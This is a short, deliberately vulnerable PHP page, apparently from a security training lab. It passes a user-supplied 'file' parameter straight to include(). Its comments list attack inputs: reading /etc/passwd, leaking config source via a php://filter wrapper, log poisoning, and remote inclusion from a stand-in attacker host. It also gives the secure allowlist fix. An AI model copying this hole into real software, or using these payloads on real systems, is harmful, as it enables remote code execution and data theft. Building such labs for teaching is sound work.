<?php
// DELIBERATELY VULNERABLE: Local & Remote File Inclusion (CWE-98).
// include() EXECUTES any PHP in the path it loads, and (with allow_url_include
// On, set in php-lab.ini) will fetch and execute a URL. Because the raw 'file'
// parameter is passed straight to include():
//   - plain LFI:        ?file=/etc/passwd
//   - source via wrapper:?file=php://filter/convert.base64-encode/resource=config.php
//   - LFI -> RCE:        poison the access log, then ?file=/var/log/apache2/access.log
//   - RFI -> RCE:        ?file=http://<attacker>/evil.php
//
// Secure version: never include() user input; map to an allowlist of templates
// and keep allow_url_include = Off.
$file = $_GET['file'] ?? 'pages/home.php';

echo "<!-- Acme KB article viewer -->\n";
include($file);   // <-- the vulnerable sink
